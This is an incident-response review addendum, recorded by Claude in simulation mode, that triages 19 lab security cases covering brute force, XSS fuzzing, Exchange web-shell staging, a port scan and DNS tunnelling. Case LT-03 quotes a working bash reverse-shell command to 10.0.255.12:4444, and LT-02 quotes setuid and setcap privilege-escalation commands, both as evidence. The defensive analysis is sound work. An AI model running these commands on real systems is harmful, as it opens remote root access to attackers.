# 08 - V3 Operational Review Addendum

Generated 2026-11-28T01:06:44+00:00 by `Week-4/IR/build_v3_addendum.py` from the recorded data. Mode: **SIMULATION ONLY** - no response action was executed. Original evidence is unchanged.

Reports 01-07 are the Week-4 record as originally generated and are left as they were. Where this addendum differs from them (case classification, ticket review status, a decision that was revised), **this addendum is the current position**. Running `ir_cli.py build` would regenerate 01-07 from the same records.

Reviewer: **Mohammed Walid** (designated analyst). Recorded by: Claude (delegated V3 operational review); the dashboard sign-in was not used for these records, and each one is marked `authenticated: false`.

## 1. Case classification (19 cases)

| Disposition | Cases |
|---|---:|
| Confirmed Incident | 0 |
| Potential Incident | 10 |
| Suspicious Activity | 5 |
| Benign Activity | 4 |
| Insufficient Evidence | 0 |

**No case is a confirmed incident.** Every attack case lacks either authorisation context (change records, scan schedules) or impact evidence (successful login, file on disk, verified C2), so the strongest cases are recorded as *potential* incidents. That is a finding, not a gap in the review.

| Case | Disposition | Severity | Confidence | Priority | QA | AI severity (recorded) |
|---|---|---|---|---|---|---|
| SIEM-WEB-001 | Suspicious Activity | Low | Moderate | P4 Low | Corrected | Medium |
| SIEM-AUTH-002 | Potential Incident | Medium | High | P3 Medium | Approved | Medium |
| SIEM-MAL-003 | Potential Incident | High | Moderate | P2 High | Corrected | High |
| SIEM-WEB-004 | Potential Incident | Medium | High | P3 Medium | Corrected | High |
| SIEM-EXCH-005 | Potential Incident | High | Moderate | P2 High | Corrected | High |
| LT-01 | Potential Incident | Medium | High | P3 Medium | Corrected | not set |
| LT-02 | Suspicious Activity | Medium | Moderate | P3 Medium | Corrected | not set |
| LT-03 | Potential Incident | High | Moderate | P2 High | Corrected | not set |
| LT-04 | Benign Activity | Informational | High | P4 Low | Corrected | not set |
| NT-01 | Potential Incident | Medium | High | P3 Medium | Corrected | not set |
| NT-02 | Suspicious Activity | Medium | Moderate | P3 Medium | Corrected | not set |
| NT-03 | Suspicious Activity | Low | Low | P4 Low | Corrected | not set |
| RT-01 | Potential Incident | High | Moderate | P2 High | Corrected | not set |
| RT-02 | Potential Incident | High | Moderate | P2 High | Approved | not set |
| RT-03 | Suspicious Activity | Medium | Moderate | P3 Medium | Corrected | not set |
| RT-04 | Potential Incident | High | High | P2 High | Corrected | not set |
| BT-01 | Benign Activity | Informational | Moderate | P4 Low | Corrected | not set |
| BT-02 | Benign Activity | Informational | Moderate | P4 Low | Corrected | not set |
| BT-03 | Benign Activity | Informational | High | P4 Low | Corrected | not set |

The dashboard showed 5 classified and 14 unclassified cases because the 14 dataset cases store their AI result in a different schema (Week-2 analysis runs) with no `severity` field, and their Week-2 reviews left `final_classification` / `final_priority` empty. They are now classified in `Week-4/Simulation/case_classifications.json`. The Week-2 analyses are untouched.

## 2. Facts, findings, hypotheses and limits per case

### SIEM-WEB-001 - High-rate HTTP requests from a single source

- **Observed facts (evidence):** source_ip=255.102.154.224, request_count=112, threshold=80, minute_utc=2025-10-07T02:14Z, top_path=/3.php, request_uri=/3.php, /1.php, /40.php (top paths)
- **Analytical finding:** 112 requests in one minute over numbered PHP paths reads as automated enumeration. The AI called the source 'internal'; it is actually reserved space, so the address is synthetic or spoofed. Severity lowered from the AI's Medium to Low: reconnaissance only, no exploitation indicator, and the alert linkage is still unproven.
- **Hypotheses (not established):** T1595 Active Scanning
- **MITRE review:** T1595 (confirmed as candidate)
- **Evidence limitations:** Row-level join between firing trigger and the 112-request group not proven (Week-2 gate 2); Source 255.102.154.224 is reserved address space - not a routable client, attribution impossible; No normal-traffic baseline for the 80 req/min threshold
- **Classification:** suspicious activity, Low severity, Moderate confidence, Needs Investigation, P4 Low; further human validation required: yes.

### SIEM-AUTH-002 - SSH brute force against root

- **Observed facts (evidence):** source_ip=183.62.140.253, failed_count=30, threshold=5, username=root, minute=Dec 10 11:01, dataset=OpenSSH_2k.log
- **Analytical finding:** 30 failed root password attempts from 183.62.140.253 in one minute (threshold 5). The full OpenSSH_2k.log has zero accepted logins from this source or for root, so this is a failed brute-force attempt, not a compromise. AI severity and confidence accepted as stated. Same source as LT-01.
- **Evidence limitations:** Original SSH event dates carry no year or timezone; Trigger-key correlation is rule-level, not exact alert-row linkage; Historical replay, not live traffic
- **Classification:** potential incident, Medium severity, High confidence, Likely True Positive, P3 Medium; further human validation required: yes.

### SIEM-MAL-003 - Suspicious executable with DNS + outbound connection

- **Observed facts (evidence):** process_image=C:\Users\WDAGUtilityAccount\AppData\Local\Temp\IXP001.TMP\2r8602.exe, parent_process=C:\Users\WDAGUtilityAccount\AppData\Local\Temp\IXP000.TMP\N1F90.exe, sha256=A1A79FEBE636F6AF95CA527BF37321A329F37BC2524414376F2727F4D9BD17C1, imphash=2EABE9054CAD5152567F0699947A2C5B, destination_ip=104.80.2.104, destination_port=443, dns_query_count=10, dataset=9c9aa5_campaign.evtx
- **Analytical finding:** Dropper chain IXP000.TMP\N1F90.exe -> IXP001.TMP\2r8602.exe, nine random-looking .lat lookups plus steamcommunity.com, then an outbound 443 connection. That pattern resembles commodity loader behaviour, but that is a hypothesis without reputation data. High severity is kept for potential impact; AI confidence 'Medium' normalised to the application enum 'Moderate'.
- **Hypotheses (not established):** T1204.002 User Execution: Malicious File; T1071.001 Application Layer Protocol: Web Protocols
- **Evidence limitations:** No hash or domain reputation lookup was performed (no TI feed in the lab); Execution intent and C2 are not confirmed; one TLS connection to 104.80.2.104:443 is not proof of C2; Process ran as WDAGUtilityAccount - a Windows Sandbox / Application Guard container; the physical host is unidentified; Sysmon timestamps are historical; _timestamp is ingestion time
- **Classification:** potential incident, High severity, Moderate confidence, Needs Investigation, P2 High; further human validation required: yes.

### SIEM-WEB-004 - Cross-site scripting (XSS) payloads

- **Observed facts (evidence):** source_ip=192.168.171.129, instances=3, request_path=/index.php, request_uri=/index.php
- **Analytical finding:** Three distinct XSS payloads from 192.168.171.129 to /index.php parameter p within three seconds (09:38:05-07), each with a different splice byte (\x0A, E2 80 AF, \x7E) - an automated filter-evasion fuzzer. High confidence that attack attempts occurred; no evidence any succeeded, and the server errored rather than reflecting. Severity lowered from the AI's High to Medium. Three tickets are three real transactions, not duplicates.
- **Hypotheses (not established):** T1190 Exploit Public-Facing Application
- **MITRE review:** T1190 (confirmed as candidate)
- **Evidence limitations:** Browser-side execution not established; All three requests returned HTTP 500 - the stored limitation text says 'HTTP 200', which does not match the evidence; Lab web application not in the repository, so the fix cannot be re-tested
- **Classification:** potential incident, Medium severity, High confidence, Likely True Positive, P3 Medium; further human validation required: yes.

### SIEM-EXCH-005 - Exchange mailbox export to OWA .aspx path

- **Observed facts (evidence):** host=win-dc-exch01.attackrange.local, mailbox=Administrator@attackrange.local, unique_events=2, role_assignments=2, content_deletions=2
- **Analytical finding:** Twice, a Mailbox Import Export role was granted to Administrator seconds before a mailbox export targeting an .aspx file under owa\auth, followed by export removal and Search-Mailbox -DeleteContent about five minutes later. That grant-export-clean-up sequence is attack-shaped (web-shell staging is the leading hypothesis), so it is classed as a potential incident rather than plain suspicious activity. The earlier human disposition SUSPICIOUS_ACTIVITY_INVESTIGATION_REQUIRED / HIGH_PROVISIONAL is preserved in the case record.
- **Hypotheses (not established):** T1114.002 Email Collection: Remote Email Collection; T1505.003 Server Software Component: Web Shell
- **Evidence limitations:** Export file creation on disk is not shown by any log; No IIS or OWA access log for the .aspx names; Authorization of the role assignments and exports is unknown; Exfiltration not established
- **Classification:** potential incident, High severity, Moderate confidence, Needs Investigation, P2 High; further human validation required: yes.

### LT-01 - SSH password guessing (verified timeline)

- **Observed facts (evidence):** host=LabSZ, source_ip=183.62.140.253
- **Analytical finding:** Sustained SSH password guessing from 183.62.140.253 against zhangyan, dff and root on LabSZ, with no accepted login anywhere in the source log. Same actor and dataset as SIEM-AUTH-002: one campaign seen at two levels. Week-2 review status 'Corrected' carried forward.
- **Evidence limitations:** Log dates have no year or timezone; Focused set is 42 of the source events; the full file has 286 Failed Password lines from the same source
- **Classification:** potential incident, Medium severity, High confidence, Likely True Positive, P3 Medium; further human validation required: yes.

### LT-02 - Privilege-sensitive sudo commands

- **Observed facts (evidence):** distinct_commands=5
- **Analytical finding:** 'sudo chmod u+s vuln' and 'sudo setcap cap_setuid+ep ./priv_esc' (6 each) are privilege-escalation set-up commands, and the file names suggest an exercise. The other commands (auditd and SplunkForwarder status and restart) are routine. Suspicious until authorization is shown. MITRE corrected: the behaviour is Setuid/Setgid abuse (T1548.001); sudo is only the delivery mechanism.
- **Hypotheses (not established):** T1548.003 Abuse Elevation Control Mechanism: Sudo and Sudo Caching
- **MITRE review:** T1548.001 (added); T1548.003 (retained secondary)
- **Evidence limitations:** PROCTITLE-only: no invoking user, no exit status, no proof the commands succeeded; No change records to show whether this was a sanctioned test
- **Classification:** suspicious activity, Medium severity, Moderate confidence, Needs Investigation, P3 Medium; further human validation required: yes.

### LT-03 - Bash reverse-shell command pattern

- **Observed facts (evidence):** host=ip-10-0-255-92, user=root, target_ip=10.0.255.12, target_port=4444, command_line=bash -c 0<&53-;exec 53<>/dev/tcp/10.0.255.12/4444;sh <&53 >&53 2>&53, process_guid={ec227f46-1086-665a-0dcf-bdc908560000}
- **Analytical finding:** Unambiguous bash /dev/tcp reverse-shell syntax to 10.0.255.12:4444, run as root on ip-10-0-255-92. The command is not in doubt; whether the shell connected is. High severity because a root shell is the worst case; Moderate confidence overall because the outcome is unknown.
- **Evidence limitations:** No Sysmon Event ID 3 - connection outcome to 10.0.255.12:4444 is unknown; Intent and interactive use unconfirmed
- **Classification:** potential incident, High severity, Moderate confidence, Likely True Positive, P2 High; further human validation required: yes.

### LT-04 - Linux start-up (benign candidate)

- **Observed facts (evidence):** host=combo
- **Analytical finding:** Routine Linux boot on host combo: kernel initialisation, memory set-up, network, syslog and bluetooth. The AI's BIOS-tampering and machine-check speculation was unsupported, as the Week-2 review already noted. Closed as benign; no response items.
- **Evidence limitations:** Benign control - no change or boot record to tie the start-up to a planned reboot
- **Classification:** benign activity, Informational severity, High confidence, Likely False Positive, P4 Low; further human validation required: no.

### NT-01 - Vertical TCP port scan

- **Observed facts (evidence):** scanner_ip=192.168.16.132, target_ip=192.168.16.130, distinct_ports=65535, tcp_records=65747, rej=65620, start_utc=2026-05-26T06:07:27.414749Z, end_utc=2026-05-26T06:19:45.683665Z
- **Analytical finding:** A full vertical TCP scan is certain: 65,747 records from 192.168.16.132 covering all 65,535 ports on 192.168.16.130 in about 12 minutes; 11 ports answered (22, 135, 139, 445, 5040, 49664-49669). The Week-2 AI missed it. Potential rather than confirmed because authorization is unknown. The same source produced the NT-02 DNS burst.
- **Evidence limitations:** Scanner authorization unknown - no scan schedule or change record
- **Classification:** potential incident, Medium severity, High confidence, Likely True Positive, P3 Medium; further human validation required: yes.

### NT-02 - DNS chunk-style query burst

- **Observed facts (evidence):** client_ip=192.168.16.132, resolver_ip=192.168.16.131, pattern=chunkNNN-hex.lab.test, burst_count=250, burst_seconds=3.552866, zone=lab.test
- **Analytical finding:** 250 sequential chunkNNN-hex queries in 3.55 seconds from 192.168.16.132 to 192.168.16.131: a tunnelling-shaped burst whose labels do carry data. Kept as suspicious, not a potential incident, because the zone and the host's NT-01 scanning both point to testing.
- **Hypotheses (not established):** T1071.004 Application Layer Protocol: DNS
- **Evidence limitations:** Whether this was authorised lab testing is unknown; lab.test is a test zone, not attacker infrastructure; Decoded labels (3,000 bytes, 38% printable) have no determined meaning; NOERROR is not exfiltration
- **Classification:** suspicious activity, Medium severity, Moderate confidence, Needs Investigation, P3 Medium; further human validation required: yes.

### NT-03 - Periodic HTTP connections to external host

- **Observed facts (evidence):** src_ip=192.168.1.199, dst_ip=46.101.251.172, dst_port=80, connection_records=24, port_reuse_groups=4
- **Analytical finding:** 24 TCP/80 connections from 192.168.1.199 to 46.101.251.172, 11 of them completed with bytes, plus repeated four-tuple groups. Consistent with polling or beaconing, and just as consistent with an updater. Low severity and Low confidence until a process can be attributed.
- **Hypotheses (not established):** T1071.001 Application Layer Protocol: Web Protocols
- **Evidence limitations:** No endpoint telemetry - the connections cannot be tied to a process; No reputation data for 46.101.251.172
- **Classification:** suspicious activity, Low severity, Low confidence, Needs Investigation, P4 Low; further human validation required: yes.

### RT-01 - plink.exe RDP tunnel

- **Observed facts (evidence):** host=PC01.example.corp, tool_path=C:\Users\IEUser\Desktop\plink.exe
- **Analytical finding:** plink.exe launched from IEUser's Desktop with -R remote forwarding, then 10.0.2.18:80 outbound and local 127.0.0.2:3389 connections: the classic RDP-over-SSH tunnel. Configuration and connections are observed; a working tunnel is not. Added a T1021.001 candidate because the forwarded port is RDP.
- **MITRE review:** T1021.001 (added candidate)
- **Evidence limitations:** Tunnel establishment and RDP session success not proven; Authorization for plink use unknown
- **Classification:** potential incident, High severity, Moderate confidence, Likely True Positive, P2 High; further human validation required: yes.

### RT-02 - Security log cleared + share access checks

- **Observed facts (evidence):** host=WIN-77LTAPHIQ1R.example.corp, account=Administrator, source_ip=10.0.2.17
- **Analytical finding:** Event 1102 shows EXAMPLE\Administrator clearing the Security log, followed by IPC$ access checks to winreg, lsarpc and srvsvc from 10.0.2.17 as user01. Log clearing is a strong defence-evasion indicator, but maintenance cannot be excluded without the session. MITRE refined: srvsvc and lsarpc access is better described as share and account discovery (T1135) than T1033.
- **Hypotheses (not established):** T1033 System Owner/User Discovery
- **MITRE review:** T1135 (added candidate); T1033 (retained low confidence)
- **Evidence limitations:** Converted 1102 event has no LogonId - session and approval cannot be determined; Original EVTX not in the converted set
- **Classification:** potential incident, High severity, Moderate confidence, Likely True Positive, P2 High; further human validation required: yes.

### RT-03 - WinRM remote command execution on DC

- **Observed facts (evidence):** host=DC1.insecurebank.local
- **Analytical finding:** winrshost.exe -> cmd.exe -> ipconfig.exe on DC1 as insecurebank\Administrator: remote discovery on a domain controller. It is equally explained by an administrator, so it is suspicious, not an incident, until the client is known.
- **Evidence limitations:** Remote client address unknown - no 4624 for LogonId 0x12fe05; Authorization of the WinRM session unknown
- **Classification:** suspicious activity, Medium severity, Moderate confidence, Needs Investigation, P3 Medium; further human validation required: yes.

### RT-04 - Winlogon Shell persistence

- **Observed facts (evidence):** host=IEWIN7, payload_path=C:\Users\IEUser\AppData\Roaming\9QxTsAU9w8gyPj4w\BRE6BgE2JubB.exe, registry_key=HKU\S-1-5-21-3583694148-1414552638-2922671848-1000\Software\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell, dropper=C:\Users\IEUser\Downloads\a.exe
- **Analytical finding:** a.exe from Downloads drops BRE6BgE2JubB.exe into a random AppData folder and appends it to Winlogon\Shell, and userinit.exe then launches it at the next logon. Persistence was configured and used. This is the strongest case in the set; it is still recorded as potential because no verdict on the binary exists.
- **Evidence limitations:** Dropper and payload hashes not in the evidence; Origin of a.exe (download source) not shown; Malicious intent not independently verified - no sandbox or TI verdict
- **Classification:** potential incident, High severity, High confidence, Likely True Positive, P2 High; further human validation required: yes.

### BT-01 - .NET native-image optimisation (benign candidate)

- **Observed facts (evidence):** host=WIN-TKC15D7KHUR
- **Analytical finding:** Six mscorsvw.exe executions under SYSTEM with ngen.exe as parent, from the genuine Framework\v4.0.30319 path: .NET native-image optimisation after an update. Closed as benign; the AI's System32 path error was corrected in Week-2.
- **Evidence limitations:** Benign intent not independently proven - no patch or .NET update record
- **Classification:** benign activity, Informational severity, Moderate confidence, Likely False Positive, P4 Low; further human validation required: no.

### BT-02 - SYSTEM service logons (benign candidate)

- **Observed facts (evidence):** host=WIN-TKC15D7KHUR
- **Analytical finding:** Two 4624 Type 5 service logons for SYSTEM (LogonId 0x3e7) with the matching 4672 special-privilege events. SeDebug, SeBackup and SeRestore on SYSTEM are expected. Closed as benign; the AI's 'unusual privileges' claim had no baseline behind it.
- **Evidence limitations:** No baseline confirming these privileges are normal for this host
- **Classification:** benign activity, Informational severity, Moderate confidence, Likely False Positive, P4 Low; further human validation required: no.

### BT-03 - Service start/stop transitions (benign candidate)

- **Observed facts (evidence):** host=WIN-TKC15D7KHUR
- **Analytical finding:** Six 7036 service-state changes (Biometric, BITS, Passport, Software Protection running then stopped, AppX Deployment): ordinary demand-start services idling out. Closed as benign.
- **Evidence limitations:** None material for a benign control
- **Classification:** benign activity, Informational severity, High confidence, Likely False Positive, P4 Low; further human validation required: no.

## 3. Week-3 SOAR ticket review

| Case | Ticket | Playbook | Decision | Reviewer note |
|---|---|---|---|---|
| SIEM-WEB-001 | 469dc3deb13a | PB-03 | DEFER | The high-rate rule did fire (112 requests in a minute against 80), but I can't validate the alert itself yet: the row-level join between the trigger and the request group is unproven, and the source 255.102.154.224 is reserved address space, so attribution is impossible. PB-03 is a reasonable fit for web-tier noise, and its single WAF-review proposal is harmless, but it isn't worth acting on until the alert is linked. Deferred pending the Week-2 gate-2 join. |
| SIEM-AUTH-002 | a823d14b61f0 | PB-01 | APPROVE | Valid alert: 30 failed root passwords from 183.62.140.253 within one minute, six times the threshold, and the full log has no accepted login from that source. PB-01 is the right playbook, and its only proposal, a 1-hour edge rate-limit, is proportionate for a failed brute force. The account-lock and host-isolation entries remain correctly prohibited. Approved for the simulated response workflow. |
| SIEM-MAL-003 | e05ccfe875e6 | PB-02 | DEFER | The detection holds up - a temp-folder dropper chain, nine random .lat lookups and an outbound 443 connection are worth an alert - and PB-02 is the right playbook. What I can't sign off is the response as proposed: host isolation leads the list, but infection is unconfirmed, there is no hash verdict, and the process ran as WDAGUtilityAccount, so the 'host' may be a sandbox container. Deferred at ticket level; the hash blocklist is approved separately as a low-impact item in Week-4. |
| SIEM-WEB-004 | 6ba5792eef66 | PB-03 | APPROVE | Valid detection for transaction ZwuU-873D9JP20xgx6@OtgAAAAA: a script payload in parameter p with a \x7E splice and debug_url=1. The server returned 500, so there's no sign of reflection, but the attempt is real. PB-03 fits, and a WAF rule review is the proportionate response; no source block given the HTTP correlation gap. This is one of three separate XSS transactions, not a duplicate ticket. |
| SIEM-WEB-004 | 843425fa737b | PB-03 | APPROVE | Second transaction (ZwuU-iAtf3OzxrG7aRST3wAAAAU), one second earlier: the same payload with a narrow no-break space (E2 80 AF) as the evasion byte, also answered with HTTP 500. The timing and variation point to an automated fuzzer. Approved under PB-03 so this Unicode-whitespace variant is folded into the same consolidated WAF review rather than handled on its own. |
| SIEM-WEB-004 | fad10ea2b71b | PB-03 | APPROVE | First of the three XSS requests (ZwuU-cU9wzVu0YTv9ijcSwAAAAI, 09:38:05), using a newline splice. Same source, same endpoint, same HTTP 500 outcome. The detection is valid and PB-03 with a review-only WAF proposal is proportionate. Approved as the third test case for the consolidated /index.php review; successful execution is still not established. |
| SIEM-EXCH-005 | 21c4515e439a | PB-04 | APPROVE | The alert is well grounded: two New-MailboxExportRequest calls writing to .aspx names under owa\auth, each preceded by a fresh Mailbox Import Export role grant and followed by removal and Search-Mailbox -DeleteContent. PB-04 capped at Tier 0 is exactly right for this - read-only verification only, every destructive action prohibited. Approving the playbook choice; the open question (did the .aspx files land on disk) is tracked as a Week-4 deferred check. Exfiltration is not confirmed. |

SIEM-WEB-004 has three tickets because the rule fired for three distinct requests (transactions ...873D9..., ...iAtf3..., ...cU9wz...). They are not duplicates.

## 4. Week-4 response decisions (current)

62 response items: 19 approved, 1 rejected, 20 deferred, 5 T0 checks done, 17 Tier-2 actions prohibited by design (no decision possible). Decision log: 92 records (append-only; the latest decision per item is current).

| Item | Tier | Decision | Analyst note |
|---|---|---|---|
| `SIEM-WEB-001:containment:propose_waf_rule_review:469dc3de` | T1 | deferred | 112 requests in one minute against an 80/min threshold, spread over numbered PHP paths (/3.php, /1.php, /40.php) that look like enumeration noise rather than a targeted application. Two things stop me approving a WAF change: the source 255.102.154.224 is reserved address space, so it cannot be a real routable client, and the row-level join between the firing trigger and this request group is still unproven (Week-2 gate 2). Deferring until the alert rows are linked; if the link holds, a rate-based WAF rule is the better fit than a path rule. |
| `SIEM-WEB-001:eradication:1-resolve-week-2-gate-2-pr` | T0 | deferred | Read-only check could not be completed from the repository: proving the trigger-to-row join needs the live OpenObserve alert rows, and OpenObserve is out of scope for changes and was not queried. Deferred, not dropped - this is the prerequisite for any decision on the source of the 112-request burst. |
| `SIEM-WEB-001:recovery:2-re-baseline-the-high-rat` | T0 | deferred | Only the alert group itself is in the evidence set; there is no normal-traffic sample to baseline the 80 req/min threshold against. Deferred until a representative week of web access logs is available - re-tuning on alert data alone would just fit the threshold to the attack. |
| `SIEM-AUTH-002:containment:rate_limit_source_ip:a823d14b` | T1 | approved | 30 failed root password attempts from 183.62.140.253 inside one minute (threshold 5), and the same address appears on 867 of the 2,000 lines in OpenSSH_2k.log. The T0 search found no accepted login from this source, so this is an attempt, not a compromise. A 1-hour edge rate-limit is proportionate and reversible. Approved as a simulated containment measure only; nothing is pushed to a real edge device. |
| `SIEM-AUTH-002:eradication:1-disable-ssh-password-aut` | T1 | approved | Root accepting password logins is what made this brute force worth attempting. Moving root to key-only (PermitRootLogin prohibit-password) removes the attack surface regardless of where the next attempt comes from. Approved for the simulation, with one precondition for any real change: confirm a working key or console path for root first so the change does not lock out administrators. This supersedes the earlier separate deferral records for this item, which stay in the log. |
| `SIEM-AUTH-002:recovery:2-search-the-full-dataset-` | T0 | done | Check completed from the repository: zero 'Accepted' logins from 183.62.140.253 and zero for root across all 2,000 lines, so a credential reset is not triggered. Side finding worth a separate look: the only accepted login in the file is user fztu from 119.137.62.142 - unrelated to this alert but not reviewed anywhere yet. |
| `SIEM-MAL-003:containment:propose_host_isolation:e05ccfe8` | T1 | deferred | 2r8602.exe (parent N1F90.exe, both under IXP00x.TMP - a self-extracting dropper pattern) made 10 DNS lookups, nine of them random-looking .lat domains plus steamcommunity.com, then connected to 104.80.2.104:443. That warrants investigation, but execution intent and C2 are not confirmed and no reputation lookup was done. The account is WDAGUtilityAccount, which points to a Windows Sandbox / Application Guard container, so isolating 'the host' first needs us to identify the physical machine behind it. Deferred pending hash verdict and host identification. |
| `SIEM-MAL-003:containment:propose_hash_blocklist:e05ccfe8` | T1 | approved | Blocking a single SHA256 (A1A79FEBE6...D17C1) on endpoints is low-impact, reversible and does not depend on the infection being confirmed - it just stops this exact binary running again while the verdict is pending. Approved as a simulated preventive control. The imphash 2EABE905... should be kept for hunting but not blocked on its own, since imphashes are shared across unrelated builds. |
| `SIEM-MAL-003:eradication:1-remove-process-image-and` | T1 | deferred | Removing 2r8602.exe and N1F90.exe now would destroy the only samples we would need for a hash verdict, and in a sandbox container the temp files may already be gone. Deferred: collect and hash both files first, confirm which machine actually held them, then remove. |
| `SIEM-MAL-003:eradication:2-add-sha256-sha256-to-the` | T1 | rejected | Rejected as written. The hash half duplicates the blocklist proposal already approved on the PB-02 containment item, and the other half - sinkholing all the queried .lat domains - rests on a domain pattern with no reputation check behind it. The pattern is consistent with commodity-loader behaviour, but that is a hypothesis, not a verdict. Re-raise the sinkhole as its own item once the nine domains have been checked against threat intelligence; steamcommunity.com must not be included. |
| `SIEM-MAL-003:recovery:3-re-image-the-affected-ho` | T1 | deferred | This action is explicitly conditional on a malicious hash verdict, which does not exist yet. Deferred. Monitoring for 104.80.2.104:443 can start now as a detection, but re-imaging waits for the verdict and for the affected machine to be identified. |
| `SIEM-WEB-004:containment:propose_waf_rule_review:6ba5792e` | T1 | approved | Transaction ZwuU-873D9JP20xgx6@OtgAAAAA: a <script> payload in parameter p with a \x7E byte spliced before javascript:, plus debug_url=1, from 192.168.171.129. The server answered HTTP 500, so there is no sign the payload was reflected or executed. A WAF rule review is proportionate: these filter-evasion variants should be covered whether or not they succeeded. Approved as a review only; no source block, since the HTTP correlation gap still applies. |
| `SIEM-WEB-004:containment:propose_waf_rule_review:843425fa` | T1 | approved | Transaction ZwuU-iAtf3OzxrG7aRST3wAAAAU is the same payload family with a narrow no-break space (E2 80 AF) as the splice character - one second before the \x7E variant, which points to an automated XSS fuzzer rather than manual testing. Also HTTP 500. Approved so this Unicode-whitespace evasion is an explicit test case in the same WAF review; handled as one consolidated change, not three separate ones. |
| `SIEM-WEB-004:containment:propose_waf_rule_review:fad10ea2` | T1 | approved | Transaction ZwuU-cU9wzVu0YTv9ijcSwAAAAI uses a newline (\x0A) splice and is the first of the three requests (09:38:05). HTTP 500 again; browser-side execution is not established. Approved as the third test case for the consolidated WAF review covering /index.php parameter p. Not a duplicate of the other two tickets - each is a distinct request and transaction. |
| `SIEM-WEB-004:eradication:1-fix-output-encoding-inpu` | T1 | approved | Three crafted inputs to parameter p all produced HTTP 500 - the application is failing on hostile input rather than handling it, which is a defect even if no script ran. Approved: context-aware output encoding and input validation on p, plus a Content-Security-Policy, fix the root cause instead of relying on the WAF. Also check what debug_url=1 enables; a debug switch reachable from the request line should not exist in production. |
| `SIEM-WEB-004:recovery:2-re-test-request-path-wit` | T0 | deferred | Cannot run yet: the lab web application is not in the repository and the fix it would verify has not been made. Deferred until after the eradication fix, then replay the three recorded payloads and expect a handled 4xx or a sanitised 200 instead of 500. |
| `SIEM-EXCH-005:containment:1-run-get-mailboxexportreq` | T0 | done | Get-MailboxExportRequest could not be run because there is no server, but the cmdlet audit log answers the question: each export (OnmrPW8m8Uv at 05:22, dYbLTCleBT at 20:03) was preceded by New-ManagementRoleAssignment a few seconds earlier and followed about five minutes later by Remove-MailboxExportRequest and Search-Mailbox. The requests no longer exist. The log shows the cmdlets succeeded; it does not show the export files were written. |
| `SIEM-EXCH-005:containment:2-check-whether-the-export` | T0 | deferred | This is the key open question - whether ZnTQs2wv.aspx and 43yYO1sP.aspx actually exist under owa\auth - and no filesystem, IIS or OWA access log for win-dc-exch01 is in the evidence (ESI-HttpProxyLogs.json is a different host and date). Deferred with a precise requirement: a directory listing of FrontEnd\HttpProxy\owa\auth plus IIS logs covering 21 Nov 2022 for requests to those two names. |
| `SIEM-EXCH-005:eradication:3-only-after-verification-` | T1 | deferred | The export requests are already gone according to the audit log, so the only thing left to remove would be the .aspx files, and their existence is unverified. Deleting them before they are collected would remove the evidence that decides whether this was web-shell staging. Deferred behind the file-existence check. |
| `SIEM-EXCH-005:recovery:4-review-exchange-rbac-rem` | T1 | approved | Two Mailbox Import Export role assignments to Administrator were each created seconds before an export - that is the grant-export-clean-up sequence, not routine administration. Reviewing and removing the assignment unless a change record approves it is low-impact and closes the path regardless of how the investigation ends. Approved as a simulated RBAC action. Exfiltration is still not confirmed. |
| `SIEM-EXCH-005:recovery:5-reset-mailbox-credential` | T1 | deferred | Conditional on confirmed misuse of Administrator@attackrange.local, which we do not have: the cmdlets ran under that identity, but nothing shows whether a person or a compromised session drove them. Deferred until the operator and session behind records 1788-1897 are identified. |
| `LT-01:containment:1-block-ssh-from-source-ip` | T1 | approved | 183.62.140.253 is the same source as SIEM-AUTH-002, and on LabSZ it is not a one-minute burst: 13 failed passwords in the focused 42 events and 286 Failed Password lines in the full log, against zhangyan, dff and root. A host-level SSH block for this one address is proportionate for a sustained guessing source and complements the edge rate-limit. Approved in simulation only. |
| `LT-01:recovery:2-confirm-no-successful-lo` | T0 | done | Confirmed from the full OpenSSH_2k.log: no accepted login for dff, root or zhangyan, and none from 183.62.140.253. The guessing did not succeed in the recorded window. Note that the log dates have no year or timezone, so this cannot be extended beyond the dataset. |
| `LT-02:containment:1-match-the-distinct-comma` | T0 | deferred | The commands to explain are 'sudo chmod u+s vuln' and 'sudo setcap cap_setuid+ep ./priv_esc' (6 each) - file names that read like a privilege-escalation exercise. There are no change records in the repository, and PROCTITLE-only audit data does not show the invoking user or whether the commands succeeded. Deferred until someone can say whether this was a sanctioned test; the auditd and SplunkForwarder status and restart commands look like ordinary operations. |
| `LT-03:containment:1-isolate-host-from-the-ne` | T1 | approved | The command line is unambiguous reverse-shell syntax (exec 53<>/dev/tcp/10.0.255.12/4444; sh <&53 >&53) running as root on ip-10-0-255-92. We cannot tell whether the connection was established, but an interactive root shell is the worst case and containment is cheap to reverse. Approved as a simulated isolation plus egress block to 10.0.255.12:4444; 10.0.255.12 itself is internal and should be looked at as a possible staging host. |
| `LT-03:eradication:2-terminate-the-bash-proce` | T1 | approved | Approved alongside the isolation: end the bash process tree (ProcessGuid {ec227f46-...-bdc908560000}) and check root persistence in cron, shell rc files and authorized_keys. Capture the process tree and open file descriptors before killing anything, so the reverse-shell evidence survives. |
| `LT-03:recovery:3-confirm-whether-the-conn` | T0 | deferred | The read-only check ran, but it could not answer the question: the Sysmon-for-Linux file contains only two Event ID 1 records and no Event ID 3, so the connection outcome stays unknown. I am recording this as deferred rather than done because the question is still open. It needs firewall or flow logs for 10.0.255.12:4444 at the time of the event. |
| `NT-01:containment:1-confirm-whether-scanner-` | T0 | deferred | The scan itself is certain - 65,747 TCP records from 192.168.16.132 covering all 65,535 ports on 192.168.16.130 in about 12 minutes - but whether it was authorised is recorded as unknown and there is no scan schedule or change record to check against. Deferred to the asset owner; the same source address also generated the NT-02 DNS burst, which makes an ad-hoc test host more likely than a scheduled scanner. |
| `NT-01:containment:2-if-unauthorised-block-sc` | T1 | deferred | Explicitly conditional on the authorisation check, which is still open. Deferred. Blocking an internal host that may be a sanctioned assessment box would cause friction without reducing risk. |
| `NT-01:recovery:3-review-which-of-the-dist` | T0 | done | Completed from the Zeek conn log: 65,524 ports REJ, 112 S0, and a handshake on 11 ports - 22, 135, 139, 445, 5040 and 49664-49669. That is a Windows host exposing SMB, RPC and SSH to the scanning segment. Next step for the owner: confirm 22 and 445 are meant to be reachable from 192.168.16.0/24. |
| `NT-02:containment:1-rate-limit-inspect-dns-f` | T1 | approved | 250 sequential chunkNNN-hex queries to lab.test in 3.55 seconds is a textbook tunnelling shape, even though lab.test is a test zone and NOERROR proves nothing about exfiltration. Inspecting and rate-limiting that one client to that one resolver for that one zone has almost no collateral impact. Approved in simulation; 192.168.16.132 is also the NT-01 scanner, so treat both cases as the same host story. |
